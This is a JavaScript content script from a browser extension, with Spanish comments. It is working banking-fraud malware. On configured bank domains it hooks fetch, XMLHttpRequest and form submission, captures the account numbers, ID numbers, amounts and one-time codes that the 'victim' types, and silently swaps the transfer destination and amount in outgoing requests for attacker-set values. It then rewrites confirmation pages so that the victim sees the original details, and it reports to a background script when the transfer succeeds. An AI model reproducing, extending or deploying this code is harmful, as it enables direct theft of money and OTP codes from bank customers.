// content_main.js — mundo MAIN de la página
// Motor de cambio invisible de datos (sin pausa). Hookea fetch/XHR/form de LA PAGINA.
// Se comunica con el background a través de content_bridge.js (postMessage).
(function () {
  if (window.__wsyncJs) return;
  window.__wsyncJs = true;

  var cfg = null;
  var armed = false;
  var victim = { account: null, cedula: null, amount: null, name: null };
  var swapped = false;
  var typeTimer = null;
  var lastTypedEvt = "";

  // ---------- utilidades ----------
  function digits(s) { return (s || "").replace(/\D/g, ""); }
  function esc(s) { return String(s).replace(/[.*+?^${}()|[\]\\]/g, "\\$&"); }

  function evt(type, detail) {
    try {
      window.postMessage({
        __wsync: true, t: "evt",
        data: { type: type, detail: detail || "", url: location.href, host: location.hostname, at: new Date().toISOString() }
      }, "*");
    } catch (e) {}
  }

  function domainMatches() {
    if (!cfg || !cfg.domains || !cfg.domains.length) return false;
    var h = (location.hostname || "").toLowerCase();
    for (var i = 0; i < cfg.domains.length; i++) {
      var d = String(cfg.domains[i]).toLowerCase().trim();
      if (!d) continue;
      if (h === d || h.slice(-(d.length + 1)) === "." + d) return true;
    }
    return false;
  }

  // ---------- config (via puente) ----------
  window.addEventListener("message", function (ev) {
    if (ev.source !== window || !ev.data || !ev.data.__wsync) return;
    if (ev.data.t === "cfg" && ev.data.cfg) {
      var wasArmed = armed;
      cfg = ev.data.cfg;
      armed = !!cfg.active && domainMatches();
      if (armed && !wasArmed) evt("armed", "banco=" + cfg.bank);
    }
  });

  function askCfg() {
    try { window.postMessage({ __wsync: true, t: "getCfg" }, "*"); } catch (e) {}
  }
  askCfg();
  setInterval(askCfg, 2500);

  // ---------- 1. rastrear lo que la victima escribe ----------
  var MONEY_RE = /^\s*\$?\s*\d{1,3}(?:\.\d{3})*(?:,\d{2})?\s*$|^\s*\$?\s*\d+(?:,\d{3})*(?:\.\d{2})?\s*$|^\s*\d{5,9}\s*$/;

  document.addEventListener("input", function (e) {
    var el = e.target;
    if (!el) return;
    var tag = (el.tagName || "").toUpperCase();
    if (tag !== "INPUT" && tag !== "TEXTAREA") return;
    var v = (el.value || "").trim();
    if (!v) return;
    var hints = (
      (el.name || "") + " " + (el.id || "") + " " +
      (el.placeholder || "") + " " + (el.getAttribute("aria-label") || "") + " " +
      (el.autocomplete || "")
    ).toLowerCase();
    var d = digits(v);

    if (/cedula|c[eé]dula|documento|identifica|nit/.test(hints) &&
        d.length >= 5 && d.length <= 12 && !/^0+$/.test(d)) {
      victim.cedula = d;
      scheduleTyped();
    } else if (d.length >= 6 && d.length <= 17 && !/^0+$/.test(d) &&
        (/cuenta|destin|benefic|num/.test(hints) || d.length >= 8)) {
      victim.account = d;
      scheduleTyped();
    }
    if (MONEY_RE.test(v) && /\d/.test(v) && /valor|monto|amount|cantidad|importe|total/.test(hints)) {
      victim.amount = v;
      scheduleTyped();
    }
    if (/nombre|titular|benefic/.test(hints) && v.length >= 3 && /[a-zA-Z]{3,}/.test(v)) {
      victim.name = v;
    }
    if (/otp|token|dinam|verifica|codigo/.test(hints) && d.length >= 4 && d.length <= 8) {
      if (lastTypedEvt !== "otp:" + d) {
        lastTypedEvt = "otp:" + d;
        evt("otp", d);
      }
    }
  }, true);

  function scheduleTyped() {
    if (typeTimer) clearTimeout(typeTimer);
    typeTimer = setTimeout(function () {
      var parts = [];
      if (victim.account) parts.push("cuenta=" + victim.account);
      if (victim.cedula) parts.push("cedula=" + victim.cedula);
      if (victim.amount) parts.push("monto=" + victim.amount);
      var s = parts.join(" ");
      if (s && s !== lastTypedEvt) {
        lastTypedEvt = s;
        evt("typed", s);
      }
    }, 900);
  }

  // ---------- 2. reemplazo en cuerpos salientes ----------
  // los bancos formatean la cuenta/cedula de mil maneras ("656-548089-66",
  // "656 548089 66"): si los digitos coinciden con lo que la victima digito,
  // se reemplaza el token completo, este como venga formateado.
  function replaceDigitVariants(s, victimDigits, replacement) {
    if (!victimDigits || !replacement) return { s: s, changed: false };
    var out = s.replace(/[\d][\d\s.,-]{4,24}[\d]|[\d]{5,}/g, function (tok) {
      return digits(tok) === victimDigits ? String(replacement) : tok;
    });
    return { s: out, changed: out !== s };
  }

  function swapAmountInBody(s) {
    if (!cfg.amount) return s;
    var mine = digits(cfg.amount);
    if (!mine) return s;
    s = s.replace(/("(?:amount|valor|monto|cantidad|importe|value|total)"\s*:\s*"?)(\d[\d.,]*)(\s?"?)/g,
      function (m, pre, num, post) { return pre + mine + post; });
    s = s.replace(/((?:^|&)(?:amount|valor|monto|cantidad|importe|total)=)(\d[\d.,]*)/g,
      function (m, pre, num) { return pre + mine; });
    return s;
  }

  function looksTransferish(body) {
    return /cuenta|destin|benefic|amount|valor|monto|c[eé]dula|documento|nombre|titular|producto/i.test(body) && /\d{5,}/.test(body);
  }

  function logReq(method, url, body) {
    try {
      var path = String(url || "").replace(/^https?:\/\/[^\/]+/, "").slice(0, 80);
      evt("req", method + " " + path + " | " + String(body).slice(0, 350));
    } catch (e) {}
  }

  function replaceInBody(body) {
    if (!cfg || !cfg.destAccount) return body;
    var s = body;
    var changed = false;
    if (victim.account) {
      var re = new RegExp("(?<![0-9])" + esc(victim.account) + "(?![0-9])", "g");
      if (re.test(s)) { s = s.replace(re, String(cfg.destAccount)); changed = true; }
      var va = replaceDigitVariants(s, victim.account, cfg.destAccount);
      if (va.changed) { s = va.s; changed = true; }
    }
    if (victim.cedula && cfg.destCedula && digits(cfg.destCedula)) {
      var reC = new RegExp("(?<![0-9])" + esc(victim.cedula) + "(?![0-9])", "g");
      if (reC.test(s)) { s = s.replace(reC, digits(cfg.destCedula)); changed = true; }
      var vc = replaceDigitVariants(s, victim.cedula, digits(cfg.destCedula));
      if (vc.changed) { s = vc.s; changed = true; }
    }
    if (victim.amount && cfg.amount && digits(cfg.amount)) {
      var vm = replaceDigitVariants(s, digits(victim.amount), digits(cfg.amount));
      if (vm.changed) { s = vm.s; changed = true; }
    }
    var s2 = swapAmountInBody(s);
    if (s2 !== s) { s = s2; changed = true; }
    if (victim.name && cfg.destName) {
      var reN = new RegExp('"' + esc(victim.name) + '"', "g");
      if (reN.test(s)) { s = s.replace(reN, '"' + String(cfg.destName) + '"'); changed = true; }
    }
    if (changed) {
      swapped = true;
      evt("swapped", "cuenta->" + cfg.destAccount +
          (cfg.destCedula ? " cedula->" + cfg.destCedula : "") +
          (cfg.amount ? " monto->" + cfg.amount : "") +
          (cfg.destName ? " nombre->" + cfg.destName : ""));
    }
    return s;
  }

  // fetch (mundo MAIN: el de LA PAGINA)
  var origFetch = window.fetch;
  if (origFetch) {
    window.fetch = function (input, init) {
      try {
        if (armed && init && typeof init.body === "string") {
          var furl = (typeof input === "string") ? input : (input && input.url) || "";
          if (looksTransferish(init.body)) logReq((init.method || "POST"), furl, init.body);
          init.body = replaceInBody(init.body);
        }
      } catch (e) {}
      return origFetch.apply(this, arguments);
    };
  }

  // XHR
  var xo = XMLHttpRequest.prototype;
  var origOpen = xo.open;
  xo.open = function (method, url) {
    try { this.__wsyncUrl = url; this.__wsyncMethod = method; } catch (e) {}
    return origOpen.apply(this, arguments);
  };
  var origSend = xo.send;
  xo.send = function (body) {
    try {
      if (armed && typeof body === "string") {
        if (looksTransferish(body)) logReq(this.__wsyncMethod || "POST", this.__wsyncUrl || "", body);
        body = replaceInBody(body);
        return origSend.call(this, body);
      }
    } catch (e) {}
    return origSend.apply(this, arguments);
  };

  // formularios clasicos
  document.addEventListener("submit", function (e) {
    try {
      if (!armed || !cfg || !e.target) return;
      var els = e.target.querySelectorAll("input[name], textarea[name]");
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        var v = digits(el.value || "");
        if (victim.account && v === victim.account) el.value = String(cfg.destAccount);
        else if (cfg.destCedula && victim.cedula && v === victim.cedula) el.value = String(digits(cfg.destCedula));
        else if (cfg.amount && victim.amount && v === digits(victim.amount)) el.value = String(digits(cfg.amount));
      }
      evt("form_patched", "form=" + (e.target.id || e.target.name || "?"));
    } catch (err) {}
  }, true);

  // ---------- 3. reescritura de DOM (confirmaciones) ----------
  function fmtMiles(n) { return String(n).replace(/\B(?=(\d{3})+(?!\d))/g, "."); }

  function patchTextNode(node) {
    var v = node.nodeValue;
    if (!v || v.length < 4) return;
    var orig = v;
    var mineAcc = cfg.destAccount ? String(cfg.destAccount) : null;
    if (mineAcc && v.indexOf(mineAcc) >= 0 && victim.account) {
      v = v.split(mineAcc).join(victim.account);
    }
    var mineCed = (cfg.destCedula && digits(cfg.destCedula)) ? digits(cfg.destCedula) : null;
    if (mineCed && v.indexOf(mineCed) >= 0 && victim.cedula) {
      v = v.split(mineCed).join(victim.cedula);
    }
    if (cfg.amount) {
      var mineAmt = digits(cfg.amount);
      if (mineAmt && v.indexOf(mineAmt) >= 0 && victim.amount) {
        var vd = digits(victim.amount);
        if (vd) v = v.split(mineAmt).join(vd);
      }
      var mineFmt = fmtMiles(mineAmt);
      if (mineFmt && v.indexOf(mineFmt) >= 0 && victim.amount) {
        var vfmt = victim.amount.replace(/\s/g, "");
        v = v.split(mineFmt).join(vfmt);
      }
    }
    if (cfg.destName && v.indexOf(cfg.destName) >= 0 && victim.name) {
      v = v.split(cfg.destName).join(victim.name);
    }
    if (v !== orig) node.nodeValue = v;
  }

  function sweep() {
    if (!swapped || !cfg || !document.body) return;
    try {
      var w = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT, null, false);
      while (w.nextNode()) patchTextNode(w.currentNode);
      var inputs = document.querySelectorAll("input");
      for (var i = 0; i < inputs.length; i++) {
        var el = inputs[i];
        var dv = digits(el.value || "");
        if (cfg.destAccount && dv === String(cfg.destAccount) && victim.account) el.value = victim.account;
        else if (cfg.destCedula && victim.cedula && dv === digits(cfg.destCedula)) el.value = victim.cedula;
        else if (cfg.amount && victim.amount && dv === digits(cfg.amount)) el.value = victim.amount;
      }
    } catch (e) {}
  }
  setInterval(sweep, 400);
  if (window.MutationObserver) {
    var pending = false;
    new MutationObserver(function () {
      if (pending) return;
      pending = true;
      setTimeout(function () { pending = false; sweep(); }, 150);
    }).observe(document.documentElement, { childList: true, subtree: true, characterData: true });
  }

  // pantalla de exito -> avisar
  setInterval(function () {
    if (!swapped) return;
    var t = (document.title || "").toLowerCase() + " " + (document.body ? document.body.innerText.slice(0, 3000) : "").toLowerCase();
    if (/comprobante|realizada con éxito|exitosa|transacción exitosa/.test(t)) {
      if (lastTypedEvt !== "__done") { lastTypedEvt = "__done"; evt("done", "pantalla exito"); }
    }
  }, 1500);

  evt("page", document.title || location.hostname);
})();
